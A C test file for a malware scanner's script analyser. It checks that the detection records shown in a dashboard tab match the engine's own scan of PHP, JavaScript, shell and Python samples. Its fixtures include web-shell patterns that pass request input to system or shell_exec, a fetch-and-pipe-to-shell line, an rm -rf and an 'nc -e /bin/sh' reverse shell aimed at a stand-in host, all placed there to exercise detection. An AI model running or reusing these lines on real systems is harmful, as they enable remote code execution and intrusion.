/*
 * script_nucleo_rows - THE PRODUCT THE SCRIPT DASHBOARD'S NUCLEO TAB READS (owner 2026-11-23: "1 agent khác làm 1 tab cho dashboard của scripting
 * language liệt kê các nucleo theo bảng"): kof_result.lineage of a script object, from the explanation run a tool asks for (kscan_explain; the viewer's
 * view_explain). One record per site the TEXT route made (kgenome_diag_scan_text, phenotype/diag_scan.h): `at` its offset in the object, `cap` its
 * nucleo, spelled by kgenome_nucleo_cap_name. The tab draws these records; it walks nothing and classifies nothing of its own.
 *
 * THE ORACLE IS THE ROUTE ITSELF: kgenome_diag_scan_text over the same bytes, in the language the parse types the object (kof_script_textual_lang of
 * ctx.subtype), with the engine's decode hook (kof_script_apply). The records must be its nodes, the same count, in the same order, with the same `at`
 * and `cap` - so the tab shows every site the engine found, and nothing that a second reading would make up.
 *
 *   1. php: a call by name (system), a request variable ($_GET), a decode (base64_decode), an eval: each at its token's offset, with its nucleo;
 *      the differential over five constructed scripts in four languages (php, javascript, shell, python with a shebang).
 *   2. a site inside a layer the program computes (eval of a joined constant) carries the offset of the open bracket of the call that runs the
 *      layer (diag_text_private.h layer_at) - a place in the object, never an offset into the computed text.
 *   3. a script the route does not read (no language named, KOF_SCRIPT_ANY: SNIFF-1 territory) has no record: the tab's "none" is the engine's.
 *   4. a php script's normalised view: its records (the route reads a php view: kgenome_diag_text_reads_view) are offsets into the VIEW's bytes,
 *      which are not the parent's - the reason the tab shows the parent's rows for a view (the viewer's dash_scored) and never the view's own.
 * Green on base: no engine code changed for the tab (the product existed); this pins the contract the tab relies on.
 */
#define _GNU_SOURCE
#include "hostile_engine.h"
#include "known_miss.h"
#include <kofmod/kofsig.h>
#include <kofmod/script.h>

#include "../../libkofeng/analyzers/parsers/scripts/script_parse.h"
#include "../../libkofeng/analyzers/parsers/scripts/script_route.h"
#include "../../libkofeng/analyzers/parsers/scripts/script_apply.h"
#include <celllysis/nucleo.h>
#include <phenotype/diag_scan.h>
#include <textual/textual.h>

static kof_engine *eng;
static kof_scanner *scr;

/* The route's own nodes of `src`, as the parse types it: the oracle. -1 when the parse does not call it a script. */
static int oracle(const char *src, struct kgenome_diag_scan **out, uint32_t *lang)
{
	struct kof_obj_ctx ctx;
	struct kof_script_info si;
	struct kgenome_diag_text_req rq;

	*out = NULL;
	memset(&ctx, 0, sizeof ctx);
	if (!kof_script_parse(kof_buf_make((const uint8_t *)src, strlen(src)), &si, &ctx) || ctx.format != KOF_FMT_SCRIPT)
		return -1;
	*lang = kof_script_textual_lang(ctx.subtype);
	memset(&rq, 0, sizeof rq);
	rq.base = (const uint8_t *)src;
	rq.size = strlen(src);
	rq.lang = *lang;
	rq.apply = kof_script_apply;
	*out = kgenome_diag_scan_text(&rq);
	return 0;
}

/* The explanation run of `src` as a file named `name`; the root object's result, or NULL. `run` is the caller's to free. */
static const struct kof_result *explain(const char *src, const char *name, kdet_run **run)
{
	struct kof_scan_option o = he_opt();
	const struct kdet_object *root;

	o.reader = 1;   /* as the viewer scans (kv_collect.c scan_option): the normalised view is built, every heuristic level */
	o.heur_level = KOF_HEUR_LEVEL_MAX;
	*run = kscan_explain(scr, src, strlen(src), name, &o);
	if (!*run || kdet_run_status(*run) || !kdet_run_count(*run))
		return NULL;
	root = kdet_run_at(*run, 0);
	return root ? &root->res : NULL;
}

/* The record at `at` with nucleo `cap`, or -1. */
static int64_t find(const struct kof_result *r, uint64_t at, uint16_t cap)
{
	uint32_t i;

	for (i = 0; r && i < r->n_lineage; i++)
		if (r->lineage[i].at == at && r->lineage[i].cap == cap)
			return i;
	return -1;
}

static uint64_t off_of(const char *src, const char *needle)
{
	const char *p = strstr(src, needle);

	return p ? (uint64_t)(p - src) : UINT64_MAX;
}

/* 1 and 2: the records are the route's nodes, record for node. */
static void differential(const char *what, const char *src, const char *name)
{
	struct kgenome_diag_scan *s;
	uint32_t lang = 0, n, i, bad = 0;
	kdet_run *run;
	const struct kof_result *r;

	CK(oracle(src, &s, &lang) == 0 && s, "%s: the oracle scan was made", what);
	r = explain(src, name, &run);
	CK(r != NULL, "%s: the explanation run answered", what);
	if (s && r) {
		n = kgenome_diag_scan_count(s);
		CK(kgenome_diag_text_serves(lang) && n >= 1u, "%s: the route reads the language and finds sites (%u)", what, n);
		CK(r->n_lineage == n, "%s: one record per site of the route (%u records, %u sites)", what, r->n_lineage, n);
		for (i = 0; i < n && i < r->n_lineage; i++) {
			const struct kgenome_diag_hit *h = kgenome_diag_scan_at(s, i);

			if (r->lineage[i].at != h->at || r->lineage[i].cap != h->cap)
				bad++;
		}
		CK(!bad, "%s: %u records differ from the route's node at their index (at, cap)", what, bad);
		for (i = 0; i < r->n_lineage; i++)
			CK(r->lineage[i].at < strlen(src), "%s: record %u at %llu is inside the object", what, i, (unsigned long long)r->lineage[i].at);
	}
	kgenome_diag_scan_free(s);
	kdet_run_free(run);
}

static void php_sites(void)
{
	static const char src[] = "<?php\n$c = $_GET['c'];\nsystem($c);\n$p = base64_decode('cGhwaW5mbygpOw==');\neval($p);\n";
	kdet_run *run;
	const struct kof_result *r = explain(src, "s.php", &run);

	CK(r != NULL && r->n_lineage >= 4u, "php: the run has the sites (%u)", r ? r->n_lineage : 0u);
	CK(find(r, off_of(src, "_GET"), KGENOME_NUCLEO_REQUEST) >= 0 || find(r, off_of(src, "$_GET"), KGENOME_NUCLEO_REQUEST) >= 0,
	   "php: $_GET is a request site at its token");
	CK(find(r, off_of(src, "system"), KGENOME_NUCLEO_EXEC_IMAGE) >= 0, "php: system is an exec-image site at its token");
	CK(find(r, off_of(src, "base64_decode"), KGENOME_NUCLEO_DECODE) >= 0, "php: base64_decode is a decode site at its token");
	CK(find(r, off_of(src, "eval"), KGENOME_NUCLEO_EVAL) >= 0, "php: eval is an eval site at its token");
	CK(!strcmp(kgenome_nucleo_cap_name(KGENOME_NUCLEO_EXEC_IMAGE), "proc-start"), "the engine spells EXEC_IMAGE proc-start (%s)",
	   kgenome_nucleo_cap_name(KGENOME_NUCLEO_EXEC_IMAGE));
	kdet_run_free(run);
}

/* 2. eval of a joined constant: the route reads the computed layer, and a site in it is placed at the bracket of the eval that runs it. */
static void layer_site(void)
{
	static const char src[] = "<?php\n$a = 'sys';\n$b = 'tem(\"id\");';\neval($a . $b);\n";
	kdet_run *run;
	const struct kof_result *r = explain(src, "l.php", &run);
	const uint64_t ev = off_of(src, "eval"), open = off_of(src, "($a");

	CK(r != NULL, "layer: the run answered");
	CK(find(r, ev, KGENOME_NUCLEO_EVAL) >= 0, "layer: the eval site");
	CK(find(r, open, KGENOME_NUCLEO_EXEC_IMAGE) >= 0, "layer: the system call of the computed text is placed at the bracket of the eval that runs it (%llu)",
	   (unsigned long long)open);
	/* the island the eval runs is an object of its own (code from its first byte): its own records are the system call's */
	{
		uint32_t i, isl = 0, sys = 0;

		for (i = 1; run && i < kdet_run_count(run); i++) {
			const struct kdet_object *o = kdet_run_at(run, i);
			uint32_t k;

			if (!o || o->res.entry_kind != KOF_ENT_SCRIPT)
				continue;
			isl++;
			for (k = 0; k < o->res.n_lineage; k++)
				sys += o->res.lineage[k].cap == KGENOME_NUCLEO_EXEC_IMAGE;
		}
		CK(isl == 1u, "layer: the eval's island is a child object (%u)", isl);
		/* KNOWN DEFECT NT-1 (2026-11-23, M): pinned here; flips to a CK when the route reads an island child as code from byte 0. */
		KM_CHECK(sys >= 1u, "NT-1: the island child `system(\"id\");` has no proc-start record of its own", "NT-1");
	}
	kdet_run_free(run);
	differential("layer", src, "l.php");
}

/* 3. no language named: not read, no record */
static void unread(void)
{
	static const char src[] = "import os\nos.system('id')\n";
	struct kgenome_diag_scan *s;
	uint32_t lang = 0;
	kdet_run *run;
	const struct kof_result *r = explain(src, "u.py", &run);

	if (oracle(src, &s, &lang) == 0)
		CK(!kgenome_diag_text_serves(lang), "unread: the parse names no language the route reads (lang %u)", lang);
	kgenome_diag_scan_free(s);
	CK(r != NULL && r->n_lineage == 0u, "unread: no record (%u)", r ? r->n_lineage : 0u);
	kdet_run_free(run);
}

/* 4. the normalised view of a php page: it has records of its own, and they are offsets into ITS bytes (the join is folded, `$f` written `system`), so
 * not one of them is a site of the parent at the parent's offset. The tab shows the parent's rows for a view. */
static void norm_view(void)
{
	static const char src[] = "<?php $f = 'sys' . 'tem'; ?>\n<p>x</p>\n<?php $f($_GET['c']); ?>\n";
	struct kof_scan_option o = he_opt();
	kdet_run *run;
	const struct kof_result *p = NULL;
	uint32_t i, k, views = 0, same = 0, n_view = 0;

	o.reader = 1;
	o.heur_level = KOF_HEUR_LEVEL_MAX;
	run = kscan_explain(scr, src, strlen(src), "n.php", &o);
	CK(run && !kdet_run_status(run) && kdet_run_count(run), "norm: the run answered");
	if (run && kdet_run_count(run))
		p = &kdet_run_at(run, 0)->res;
	CK(p && p->n_lineage >= 2u, "norm: the parent has its sites (%u)", p ? p->n_lineage : 0u);
	for (i = 1; p && i < kdet_run_count(run); i++) {
		const struct kdet_object *v = kdet_run_at(run, i);

		if (!v || v->res.level != KOF_LEVEL_NORMALIZE)
			continue;
		views++;
		n_view += v->res.n_lineage;
		for (k = 0; k < v->res.n_lineage; k++)
			if (find(p, v->res.lineage[k].at, v->res.lineage[k].cap) >= 0)
				same++;
	}
	CK(views == 1u, "norm: the php page has one normalised view in the run (%u)", views);
	CK(n_view >= 2u, "norm: the view has records of its own (%u)", n_view);
	CK(!same, "norm: %u of the view's records sit at a parent site's offset: the view's offsets are its own bytes'", same);
	kdet_run_free(run);
}

int main(void)
{
	eng = keng_open(HE_DB);
	scr = eng ? kscan_new(eng) : NULL;
	CK(scr != NULL, "the engine opened");
	if (!scr)
		return 1;
	php_sites();
	differential("php", "<?php\n$c = $_GET['c'];\nsystem($c);\n$p = base64_decode('cGhwaW5mbygpOw==');\neval($p);\n", "d.php");
	differential("php page", "<p>x</p><?php echo shell_exec($_POST['q']); ?><b>y</b><?php passthru('ls'); ?>\n", "p.php");
	differential("js", "#!/usr/bin/env node\nvar cp = require('child_process');\ncp.exec('id');\neval(atob('YWxlcnQoMSk='));\n", "j.js");
	differential("shell", "#!/bin/sh\ncurl -s http://h/x | sh\nrm -rf /tmp/x\nnc -e /bin/sh h 4444\n", "s.sh");
	differential("python", "#!/usr/bin/env python3\nimport os, base64\nos.system('id')\nexec(base64.b64decode('cHJpbnQoMSk='))\n", "p.py");
	layer_site();
	unread();
	norm_view();
	kscan_free(scr);
	keng_close(eng);
	printf("script_nucleo_rows: %s (%u checks)\n", he_fails || km_failed() ? "FAIL" : "ok", he_checks);
	return he_fails || km_failed() ? 1 : 0;
}
